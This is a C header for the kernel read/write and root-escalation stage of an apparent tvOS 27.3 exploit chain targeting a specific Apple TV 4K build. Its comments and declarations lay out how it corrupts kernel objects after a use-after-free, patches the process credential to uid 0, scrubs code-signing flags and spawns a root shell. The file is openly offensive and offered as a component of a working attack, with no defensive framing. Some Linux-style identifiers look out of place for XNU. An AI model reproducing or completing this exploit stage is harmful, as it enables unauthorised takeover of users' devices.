/* krw.h - kernel read/write + root escalation stage for the tvOS 27.3
 * exploit chain (Apple TV 4K 3gen, T8110, build 24K5286g).
 *
 * Implements the standard iOS/XNU 27 primitives stage that runs after either
 * trigger wins a kernel-memory primitive:
 *   1. task-agnostic kR/W via a corrupted ipc_port / vm_map / vnode object
 *   2. current_proc walk to self credential (via mach_task_self() port)
 *   3. ucred patch (cr_uid/cr_svuid/cr_ruid/cr_euid = 0, csflags scrub)
 *   4. post-escalation shell
 */
#ifndef KRW_H
#define KRW_H

#include <stdint.h>
#include <stddef.h>

struct krw {
    uint64_t kslide;          /* kernel slide, filled by the leak stage   */
    int      fd_kmem;         /* not used on tvOS; kept for compat        */
    /* resolved kernel addrs (slide-relative bases from the target build) */
    uint64_t a_current_proc;
    uint64_t a_proc_ucred;
    uint64_t a_ucred_cr_uid;
    uint64_t a_ipc_port_copyout;
    uint64_t a_task_get_external_representation;
    /* kernel address of our own mach_task_self() port, set by trigger via
     * krw_bind_self_port_addr() before krw_root() is called */
    uint64_t self_port_addr;
};

int  krw_init(struct krw *k);
void krw_kread (struct krw *k, uint64_t addr, void *buf, size_t len);
void krw_kwrite(struct krw *k, uint64_t addr, const void *buf, size_t len);
int  krw_root (struct krw *k);   /* returns 0 on success */
int  krw_apply_self_port(struct krw *k);

/* trigger API: wire up the primitive after the UAF is won */
void krw_bind_kread(uint64_t (*fn)(uint64_t));
void krw_bind_kwrite(void (*fn)(uint64_t, uint64_t));
void krw_bind_self_port_addr(uint64_t addr);

/* leak published by the winning trigger (defined in trigger_*.c) */
extern uint64_t g_vmalloc_leak;
extern uint64_t g_kimage_base_static;

/* helper: resolve from symbol names in the target kernelcache using
 * kx_table (generated from kernel.symtab.txt of this exact build) */
uint64_t krw_sym(const char *name);

#endif /* KRW_H */